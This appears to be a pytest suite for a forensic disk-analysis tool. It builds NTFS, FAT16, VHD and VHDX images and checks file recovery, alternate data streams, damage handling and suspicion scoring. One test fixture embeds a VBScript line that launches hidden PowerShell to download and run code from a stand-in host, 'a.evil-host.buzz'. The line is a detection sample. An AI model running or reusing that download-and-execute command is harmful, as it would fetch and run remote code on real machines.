"""Virtual disks and file systems. The NTFS writer's images were also mounted by macOS, with the same content; FAT images of the system tools are not kept here."""
import random, struct
import pytest
import diskbuild as b
from slk import fat, filetype as ft, ntfs, pipeline, vdisk

R = random.Random(4)
TEXT = (b'The quick brown fox. ' * 400 + bytes(5000) + b'abcd' * 3000 + R.randbytes(3000)) * 4
FILES = {'資料夾/invoice 2026.pdf.lnk': b'L' * 9000, 'small.txt': b'tiny', 'x/empty.txt': b'', 'x/y/z.bin': R.randbytes(60000), 'x/packed.txt': TEXT, 'x/gap.bin': b'start'.ljust(70000, b'\0') + bytes(131072) + b'end', 'x/y/noise.bin': R.randbytes(150000)}

@pytest.fixture(scope='module')
def disk(): return b.ntfs(FILES, clusters=512, packed=('x/packed.txt', 'x/gap.bin', 'x/y/noise.bin'), split=('x/y/z.bin',), streams={'small.txt': {'Zone.Identifier': b'[ZoneTransfer]', 'hidden.ps1': b'Write-Host 1'}}, scatter=True)

def fat16(files):
    """One folder deep, one file per call of the closure; long names."""
    cs, count = 2048, 5000; fat_ = bytearray(struct.pack('<HH', 0xFFF8, 0xFFFF).ljust(2 * (count + 2), b'\0')); heap = bytearray(count * cs); nxt = [2]
    def put(d, step=1):
        n = max(1, -(-len(d) // cs)); cl = [nxt[0] + i * step for i in range(n)]; nxt[0] += n * step
        for i, c in enumerate(cl): heap[(c - 2) * cs:(c - 1) * cs] = d[i * cs:(i + 1) * cs].ljust(cs, b'\0'); struct.pack_into('<H', fat_, 2 * c, cl[i + 1] if i + 1 < n else 0xFFFF)
        return cl[0]
    def entry(name, attr, c, size, k):
        u = name.encode('utf-16le') + b'\0\0'; u = u.ljust(-(-len(u) // 26) * 26, b'\xff'); n = len(u) // 26; out = b''
        for i in range(n, 0, -1): p = u[26 * i - 26:26 * i]; out += bytes([i | (64 if i == n else 0)]) + p[:10] + b'\x0f\0\0' + p[10:22] + b'\0\0' + p[22:]
        return out + b'F%07dTXT' % k + bytes([attr]) + bytes(14) + struct.pack('<HI', c, size)
    root, subs = b'\xe5' + b'DELETED TXT' + bytes(20) + b'VOLUME     \x08' + bytes(20), {}
    for k, (p, d) in enumerate(files.items()):
        q, _, n = p.rpartition('/'); e = entry(n, 0x22, put(d, 2) if d else 0, len(d), k); 
        if q: subs[q] = subs.get(q, b'') + e
        else: root += e
    for k, (q, e) in enumerate(subs.items()): root += entry(q, 16, put(b'.          \x10' + bytes(20) + b'..         \x10' + bytes(20) + e), 0, 900 + k)
    per = -(-len(fat_) // 512); boot = struct.pack('<3s8sHBHBHHBHHHII', b'\xeb<\x90', b'MSDOS5.0', 512, 4, 1, 2, 512, 0, 0xF8, per, 63, 255, 0, 1 + 2 * per + 32 + count * 4).ljust(510, b'\0') + b'\x55\xaa'
    return boot + bytes(fat_).ljust(per * 512, b'\0') * 2 + root.ljust(512 * 32, b'\0') + bytes(heap)

read = lambda raw: {c['name']: c for c in vdisk.analyze(raw)['children']}
def same(raw, want): got = read(raw); assert {n: c['data'] for n, c in got.items()} == want; return got

def test_ntfs(disk):
    got = same(disk, {**FILES, 'small.txt:hidden.ps1': b'Write-Host 1'}); assert disk[got['x/y/z.bin']['offset']:].startswith(FILES['x/y/z.bin'][:4096]) and b'tiny' in disk[got['small.txt']['offset']:][:1024]
    assert any('alternate data stream' in f['what'] for f in vdisk.analyze(disk)['findings'])

def test_fat16():
    fs = {'a b.txt': b'x' * 5000, 'empty': b'', '資料夾/很長的檔名 invoice 2026 final version.js': b'var a' * 2000}; raw = fat16(fs); got = same(raw, fs); assert raw[got['a b.txt']['offset']:][:2048] == b'x' * 2048 and all('hidden' in c['note'] for c in got.values())

WRAP = {'mbr': b.mbr, 'gpt': b.gpt, 'fixed vhd': lambda d: b.vhd(b.mbr(d), False), 'dynamic vhd': lambda d: b.vhd(b.mbr(d)), 'vhdx': lambda d: b.vhdx(b.gpt(d)), 'vhdx, no table': b.vhdx, 'vhdx, large sectors': lambda d: b.vhdx(d, 32 << 20, 4096)}
@pytest.mark.parametrize('how', WRAP)
def test_containers(disk, how):
    raw = WRAP[how](disk); assert ft.identify(raw, 'a.img') == (ft.VHDX if 'vhdx' in how else ft.VHD if 'vhd' in how else ft.DISK)
    got = same(raw, {**FILES, 'small.txt:hidden.ps1': b'Write-Host 1'}); assert raw[got['x/y/z.bin']['offset']:].startswith(FILES['x/y/z.bin'][:4096])

def test_what_cannot_be_read_is_said(disk):
    d = bytearray(b.vhd(disk)); d[63] = d[len(d) - 449] = 4; what = lambda r: ' '.join(f['what'] for f in vdisk.analyze(bytes(r))['findings'])
    assert 'changes to another disk' in what(d) and 'not closed properly' in what(b.vhdx(disk, dirty=True)) and 'encrypted or empty' in what(b.vhd(bytes(1 << 20))) and 'NOT OPENED' in what(b.vhdx(disk)[:3 << 20])

def test_in_a_case(tmp_path, fx64):
    p = tmp_path / 'scan.vhdx'; p.write_bytes(b.vhdx(b.ntfs({'docs/run.vbs': b'CreateObject("WScript.Shell").Run "powershell -w hidden -c iex (New-Object Net.WebClient).DownloadString(\'http://a.evil-host.buzz/x\')", 0', 'lib.dll': fx64.data}, 512)))
    res = pipeline.run_case(str(p), str(tmp_path / 'o')); got = {r['file']: r for r in res['files']}; assert set(got) == {'scan.vhdx', 'docs/run.vbs', 'lib.dll'} and got['scan.vhdx']['suspicion']['level'] == 'high' and got['lib.dll']['type'] == 'dll'

@pytest.mark.parametrize('kind', ['ntfs', 'fat', 'vhd', 'vhdx'])
def test_damage(disk, kind):
    small = b.ntfs({'a/b.txt': b'x' * 9000, 'c.txt': TEXT[:20000]}, 256, packed=('c.txt',)); raw = {'ntfs': small, 'fat': fat16({'a/b.txt': b'x' * 9000, 'c': b'y' * 50}), 'vhd': b.vhd(small), 'vhdx': b.vhdx(small)}[kind]; rnd = random.Random(kind)
    hot = [i for i in range(0, len(raw), 64) if any(raw[i:i + 64])]
    for _ in range(150):
        d = bytearray(raw)
        for _ in range(4): d[rnd.choice(hot) + rnd.randrange(64)] = rnd.choice((0, 1, 255, rnd.randrange(256)))
        vdisk.analyze(bytes(d))

def test_ordinary_data_is_no_disk(): assert ft.identify((bytes(510) + b'\x55\xaa').ljust(70000, b'x'), 'a.bin') == ft.DATA
